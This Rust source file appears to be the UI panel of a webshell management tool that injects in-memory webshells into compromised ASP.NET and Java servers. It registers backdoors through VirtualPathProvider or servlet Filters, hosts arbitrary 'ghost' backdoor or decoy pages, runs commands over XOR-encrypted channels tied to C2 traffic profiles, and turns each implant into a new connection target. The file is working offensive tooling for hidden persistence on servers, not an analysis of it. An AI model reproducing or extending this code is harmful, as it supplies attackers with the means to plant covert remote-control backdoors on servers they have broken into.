//! Memshell injector panel (cpui port).

use super::*;
use cpui::{FileDialog, Key, Shortcut};

const GHOST_PAGE_DIALOG: &str = "postex_memshell_ghost_page";

struct MemshellInjectorState {
    mode: String,
    inject_kind: String,
    ghost_contents: String,
    url_pattern: String,
    filter_name: String,
    c2_profile: String,
    password: String,
    secret_key: String,
    header_name: String,
    confirming_remove: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
    pending_create: Option<PendingResult<crate::backend::PublicShellProfile>>,
}

impl Default for MemshellInjectorState {
    fn default() -> Self {
        Self {
            mode: "profile".to_string(),
            inject_kind: "vpp".to_string(),
            ghost_contents: String::new(),
            url_pattern: "/api/report.aspx".to_string(),
            filter_name: "wsnext_ms".to_string(),
            c2_profile: String::new(),
            password: "pass".to_string(),
            secret_key: String::new(),
            header_name: "X-Report-Token".to_string(),
            confirming_remove: false,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
            pending_create: None,
        }
    }
}

pub fn render_memshell_injector(ui: &mut Ui<'_>, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemshellInjector);
    let runtime_lower = state
        .find_shell(shell_id)
        .map(|s| format!("{:?}", s.runtime).to_ascii_lowercase())
        .unwrap_or_default();
    let family = ws_family::family_for_runtime(&runtime_lower);
    let is_dotnet = family.is_some_and(|f| {
        matches!(
            f.id,
            ws_family::FamilyId::CSharp | ws_family::FamilyId::NetCore
        )
    });
    if is_dotnet {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st
            .url_pattern
            .trim()
            .eq_ignore_ascii_case("/api/report.aspx")
        {
            st.url_pattern = "/api/report.aspx".to_string();
        }
    }

    // Ghost page file picker (non-blocking).
    if let Some(path) = ui
        .file_dialog_result(GHOST_PAGE_DIALOG)
        .and_then(|paths| paths.first().cloned())
    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        match std::fs::read_to_string(&path) {
            Ok(text) => st.ghost_contents = text,
            Err(e) => st.error = Some(format!("读取页面文件失败: {e}")),
        }
    }

    let mut do_inject = false;
    let mut do_remove = false;
    let mut do_list = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;
    let mut created_target: Option<crate::backend::PublicShellProfile> = None;
    let mut do_create_target = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending_create) {
            match res {
                Ok(saved) => created_target = Some(saved),
                Err(e) => st.error = Some(format!("创建内存马连接目标失败: {e}")),
            }
        }
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("memshell", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("内存马操作失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }
    if let Some(saved) = created_target {
        let label = if saved.remark.trim().is_empty() {
            saved.url.clone()
        } else {
            saved.remark.clone()
        };
        state.toast_success(format!(
            "已创建内存马连接目标: {label}（沿用源目标密码/密钥）"
        ));
        state.push_log(
            LogLevel::Info,
            format!("[{shell_id}] 已创建内存马连接目标 {label}"),
        );
        if !state.shells.iter().any(|s| s.id == saved.id) {
            state.shells.push(saved.clone());
        }
        state.emit_event(UiEvent::RefreshShells);
        state.emit_event(UiEvent::OpenWorkbench {
            shell_id: saved.id.clone(),
            tab: None,
        });
    }

    let esc = ui.key_pressed(Key::Escape);
    let hotkey = ui.shortcut_pressed(Shortcut::command(Key::Enter));
    if esc {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.confirming_remove {
            st.confirming_remove = false;
        }
    } else if hotkey {
        let (loading, confirming) = {
            let st = state
                .workbench_store
                .get_or_default::<MemshellInjectorState>(shell_id);
            (st.pending.is_some(), st.confirming_remove)
        };
        if !loading && !confirming {
            do_inject = true;
        }
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        let loading = st.pending.is_some();
        ui.row()
            .fill()
            .items_center()
            .px(10)
            .gap(6)
            .children(|ui| {
                if ui
                    .button("列出")
                    .outline()
                    .small()
                    .disabled(loading)
                    .clicked()
                {
                    st.confirming_remove = false;
                    do_list = true;
                }
                if ui
                    .button("卸载")
                    .danger()
                    .small()
                    .disabled(loading)
                    .clicked()
                {
                    st.confirming_remove = true;
                }
                ui.spacer();
                if loading {
                    if ui.button("取消").outline().small().clicked() {
                        do_cancel = true;
                    }
                    ui.spinner().size(12);
                }
                if ui
                    .button("注入内存马")
                    .primary()
                    .small()
                    .disabled(loading)
                    .tooltip("执行部署操作 (Ctrl+Enter)")
                    .clicked()
                {
                    st.confirming_remove = false;
                    do_inject = true;
                }
            });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前请求");
    }

    // Inline uninstall confirmation bar.
    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.confirming_remove && st.pending.is_none() {
            let target_name = if is_dotnet {
                if st.url_pattern.trim().is_empty() {
                    "/api/report.aspx".to_string()
                } else {
                    st.url_pattern.trim().to_string()
                }
            } else if st.filter_name.trim().is_empty() {
                "默认 Filter".to_string()
            } else {
                st.filter_name.trim().to_string()
            };
            ui.row()
                .w_fill()
                .items_center()
                .bg(palette.danger_soft)
                .px(10)
                .py(4)
                .gap(6)
                .children(|ui| {
                    ui.text(format!(
                        "确认卸载{}「{target_name}」？按 Esc 可取消。",
                        if is_dotnet { "内存马" } else { " Filter" }
                    ))
                    .text_sm()
                    .font_semibold()
                    .text_color(palette.danger);
                    ui.spacer();
                    if ui.button("取消").outline().small().clicked() {
                        st.confirming_remove = false;
                    }
                    if ui.button("确认卸载").danger().small().clicked() {
                        st.confirming_remove = false;
                        do_remove = true;
                    }
                });
            components::hline(ui, &palette);
        }
    }

    let shell_c2_profile = state
        .find_shell(shell_id)
        .map(|s| s.c2_profile.trim().to_string())
        .unwrap_or_default();
    let mut profile_options: Vec<String> = state.c2_profiles.clone();
    for sample in state.backend.sample_c2_profiles() {
        if !profile_options.iter().any(|n| n == &sample.name) {
            profile_options.push(sample.name);
        }
    }

    if is_dotnet {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        plugin_form_strip(ui, &palette, |ui| {
            ui.row().w_fill().items_center().gap(6).children(|ui| {
                form_label(ui, &palette, "注入类型:");
                let vpp = if st.inject_kind == "vpp" {
                    ui.button("VPP 内存马 (WSNP)").small().primary()
                } else {
                    ui.button("VPP 内存马 (WSNP)").small().ghost()
                };
                if vpp.clicked() {
                    st.inject_kind = "vpp".to_string();
                }
                let ghost = if st.inject_kind == "ghost" {
                    ui.button("GhostWebshell 虚拟页面").small().primary()
                } else {
                    ui.button("GhostWebshell 虚拟页面").small().ghost()
                };
                if ghost.clicked() {
                    st.inject_kind = "ghost".to_string();
                }
                form_label(ui, &palette, "路由路径:");
                form_input(ui, &mut st.url_pattern, 150.0, "/api/report.aspx");
            });
            if st.inject_kind == "ghost" {
                ui.row().w_fill().items_center().gap(6).children(|ui| {
                    form_label(ui, &palette, "页面内容:");
                    if ui.button("从本地文件载入").outline().small().clicked() {
                        ui.show_file_dialog(
                            GHOST_PAGE_DIALOG,
                            FileDialog::open_file().filter(
                                "Web Page",
                                &["aspx", "ashx", "asp", "html", "htm", "txt"],
                            ),
                        );
                    }
                    components::status_badge(
                        ui,
                        format!("{} 字节", st.ghost_contents.len()),
                        BadgeTone::Neutral,
                    );
                });
                ui.column()
                    .w_fill()
                    .h(132.0)
                    .bg(palette.code_bg)
                    .border(1.0, palette.border)
                    .rounded(2.0)
                    .children(|ui| {
                        code_editor::render(
                            ui,
                            &palette,
                            &format!("ms_ghost_{shell_id}"),
                            &mut st.ghost_contents,
                            CodeLang::CStyle,
                            true,
                            true,
                            true,
                            "贴入要在该虚拟路径返回的内容，如 ASPX / ASHX / HTML / 文本页面",
                        );
                    });
                ui.text(
                    "说明: GhostWebshell 通过 ASP.NET VirtualPathProvider 在指定虚拟路径直接返回自定义页面内容，不走 WSNP 协议；可托管任意 aspx/ashx/html（如独立后门页、诱饵页或自写脚本）。路径带 .aspx/.ashx 扩展名时由 ASP.NET 编译执行；列表/卸载用于管理已注册的虚拟页面。",
                )
                .text_sm()
                .text_color(palette.text_muted);
            } else {
                ui.row().w_fill().items_center().gap(6).children(|ui| {
                    form_label(ui, &palette, "连接密码:");
                    form_input(ui, &mut st.password, 130.0, "留空则不校验请求头");
                    form_label(ui, &palette, "请求头:");
                    form_input(ui, &mut st.header_name, 140.0, "X-Report-Token");
                    form_label(ui, &palette, "通信密钥:");
                    form_input(ui, &mut st.secret_key, 140.0, "留空则请求体不加密");
                });
                ui.text(
                    "说明: .NET 内存马通过 ASP.NET VirtualPathProvider 注册，向“路由路径”POST WSNP v1 JSON（请求头 <请求头名称>: <连接密码>，请求体可用通信密钥 XOR）。路由路径需带 ASP.NET 扩展名（如 .aspx，未带扩展名会自动补 .aspx）。注入后可把目标 URL 指向该路径并用当前目标的通信密钥/连接方式访问；“列出/卸载”用于管理已注册的 VirtualPathProvider。",
                )
                .text_sm()
                .text_color(palette.text_muted);
            }
        });
    } else {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.c2_profile.is_empty() || !profile_options.contains(&st.c2_profile) {
            st.c2_profile =
                if !shell_c2_profile.is_empty() && profile_options.contains(&shell_c2_profile) {
                    shell_c2_profile.clone()
                } else {
                    profile_options.first().cloned().unwrap_or_default()
                };
        }
        plugin_form_strip(ui, &palette, |ui| {
            ui.row().w_fill().items_center().gap(6).children(|ui| {
                form_label(ui, &palette, "注入类型:");
                let prof = if st.mode == "profile" {
                    ui.button("流量模板内存马 (推荐)").small().primary()
                } else {
                    ui.button("流量模板内存马 (推荐)").small().ghost()
                };
                if prof.clicked() {
                    st.mode = "profile".to_string();
                }
                let json_btn = if st.mode == "json" {
                    ui.button("内置 JSON 内存马").small().primary()
                } else {
                    ui.button("内置 JSON 内存马").small().ghost()
                };
                if json_btn.clicked() {
                    st.mode = "json".to_string();
                }
            });
            ui.row().w_fill().items_center().gap(6).children(|ui| {
                form_label(ui, &palette, "路由路径:");
                form_input(ui, &mut st.url_pattern, 150.0, "/api/report.aspx");
                form_label(ui, &palette, "Filter 名称:");
                form_input(ui, &mut st.filter_name, 140.0, "wsnext_ms");
                if st.mode == "profile" {
                    form_label(ui, &palette, "流量模板:");
                    let opts: Vec<(String, String)> = profile_options
                        .iter()
                        .map(|n| (n.clone(), n.clone()))
                        .collect();
                    if !opts.is_empty() {
                        if !opts.iter().any(|(v, _)| v == &st.c2_profile) {
                            st.c2_profile = opts[0].0.clone();
                        }
                        ui.select(&mut st.c2_profile, &opts).w(220.0).small();
                    } else {
                        ui.text("(无可用流量模板)").muted();
                    }
                    if !shell_c2_profile.is_empty() && st.c2_profile == shell_c2_profile {
                        components::status_badge(ui, "当前目标绑定", BadgeTone::Accent);
                    }
                }
            });
            if st.mode == "profile" {
                ui.text(
                    "说明: 可选择任意已保存或内置的流量模板(c2_profile)生成并注入内存马：请求载体、加密链、响应封装均按所选模板生成，认证密钥沿用当前目标（无需手填密码）。注入后点下方按钮可自动用同一密码/密钥/流量模板创建连接目标（URL = 当前 origin + 路由路径）。",
                )
                .text_sm()
                .text_color(palette.text_muted);
                ui.row().w_fill().items_center().gap(6).children(|ui| {
                    if ui
                        .button("一键创建内存马连接目标（沿用当前目标密码/密钥）")
                        .outline()
                        .small()
                        .clicked()
                    {
                        do_create_target = true;
                    }
                    components::status_badge(
                        ui,
                        "注入成功后使用；复用源目标认证密钥",
                        BadgeTone::Neutral,
                    );
                });
                if profile_options.is_empty() {
                    ui.text(
                        "当前没有可用流量模板：请先在流量配置页保存模板，或改用“内置 JSON 内存马”。",
                    )
                    .text_sm()
                    .text_color(palette.warning);
                }
            } else {
                ui.row().w_fill().items_center().gap(6).children(|ui| {
                    form_label(ui, &palette, "连接密码:");
                    form_input(ui, &mut st.password, 150.0, "留空则不做请求头校验");
                    form_label(ui, &palette, "通信密钥:");
                    form_input(ui, &mut st.secret_key, 160.0, "留空则请求体不加密");
                    form_label(ui, &palette, "请求头:");
                    form_input(ui, &mut st.header_name, 150.0, "X-Report-Token");
                });
                ui.text(
                    "说明: 内置 JSON 协议 Filter 内存马，请求头 <请求头名称>: <连接密码>，请求体 JSON（op=ping|exec，可选用通信密钥 XOR）。",
                )
                .text_sm()
                .text_color(palette.text_muted);
            }
        });
    }

    let console_h = (ui.window_size().1 - 300.0).clamp(180.0, 520.0);
    ui.column().fill().px(10).py(8).children(|ui| {
        let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
            let st = state
                .workbench_store
                .get_or_default::<MemshellInjectorState>(shell_id);
            (
                st.pending.is_some(),
                st.last_task_id.clone(),
                st.last_elapsed_ms,
                st.last_meta.clone(),
                std::mem::take(&mut st.console),
                std::mem::take(&mut st.output),
                st.show_raw,
                st.error.take(),
            )
        };
        render_console_pane(
            ui,
            &palette,
            state,
            &format!("ms_inj_out_{shell_id}"),
            loading,
            tid.as_deref(),
            elapsed,
            meta.as_deref(),
            console_h,
            &mut console,
            &mut raw,
            &mut show_raw,
            &mut err,
        );
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        st.console = console;
        st.output = raw;
        st.show_raw = show_raw;
        st.error = err;
    });

    if do_list || do_inject || do_remove {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.pending.is_none() {
            if is_dotnet {
                let ghost = st.inject_kind.eq_ignore_ascii_case("ghost");
                if ghost && do_inject && st.ghost_contents.trim().is_empty() {
                    st.error = Some(
                        "GhostWebshell 需要填写页面内容（可直接粘贴或从本地文件载入）".to_string(),
                    );
                } else {
                    let (method, mut args) = if do_list {
                        ("list", json!({}))
                    } else if do_remove {
                        ("remove", json!({}))
                    } else {
                        ("inject", json!({}))
                    };
                    if ghost {
                        if do_inject {
                            args["virtualPath"] = Value::String(st.url_pattern.trim().to_string());
                            args["contents"] = Value::String(st.ghost_contents.clone());
                            args["type"] = Value::String("aspx".to_string());
                        }
                        if do_remove {
                            args["virtualPath"] = Value::String(st.url_pattern.trim().to_string());
                        }
                        st.error = None;
                        st.last_meta = Some(format!("ghostwebshell.{method}"));
                        st.started_at = Some(Instant::now());
                        st.pending = Some(backend.invoke_module(
                            shell_id,
                            "ghostwebshell",
                            build_module_params(method, args),
                        ));
                    } else {
                        if do_inject {
                            args["type"] = Value::String("vpp".to_string());
                            args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                            args["password"] = Value::String(st.password.trim().to_string());
                            if !st.secret_key.trim().is_empty() {
                                args["secretKey"] =
                                    Value::String(st.secret_key.trim().to_string());
                            }
                            args["headerName"] = Value::String(st.header_name.trim().to_string());
                        }
                        st.error = None;
                        st.last_meta = Some(format!("memshell.dotnet.{method}"));
                        st.started_at = Some(Instant::now());
                        st.pending = Some(backend.invoke_module(
                            shell_id,
                            "memshell",
                            build_module_params(method, args),
                        ));
                    }
                }
            } else if do_inject && st.mode == "profile" {
                let prof = st.c2_profile.trim().to_string();
                if prof.is_empty() {
                    st.error = Some("请选择流量模板(c2_profile)".to_string());
                } else {
                    let url = st.url_pattern.trim().to_string();
                    let filter = st.filter_name.trim().to_string();
                    st.error = None;
                    st.last_meta = Some(format!("memshell.injectProfile · {prof}"));
                    st.started_at = Some(Instant::now());
                    st.pending =
                        Some(backend.memshell_inject_profile(shell_id, url, filter, prof));
                }
            } else {
                let (method, mut args) = if do_list {
                    ("list", json!({}))
                } else if do_remove {
                    ("remove", json!({}))
                } else {
                    ("inject", json!({}))
                };
                if do_inject {
                    args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                    args["password"] = Value::String(st.password.trim().to_string());
                    if !st.secret_key.trim().is_empty() {
                        args["secretKey"] = Value::String(st.secret_key.trim().to_string());
                    }
                    args["headerName"] = Value::String(st.header_name.trim().to_string());
                }
                if (do_inject || do_remove) && !st.filter_name.trim().is_empty() {
                    args["filterName"] = Value::String(st.filter_name.trim().to_string());
                }
                st.error = None;
                st.last_meta = Some(format!("memshell.{method}"));
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "memshell",
                    build_module_params(method, args),
                ));
            }
        }
    }

    if do_create_target {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.pending_create.is_none() {
            let url = st.url_pattern.trim().to_string();
            let filter = st.filter_name.trim().to_string();
            let prof = st.c2_profile.trim().to_string();
            if prof.is_empty() {
                st.error = Some("请选择流量模板(c2_profile)".to_string());
            } else {
                st.error = None;
                st.pending_create =
                    Some(backend.memshell_create_target(shell_id, url, filter, prof));
            }
        }
    }
}
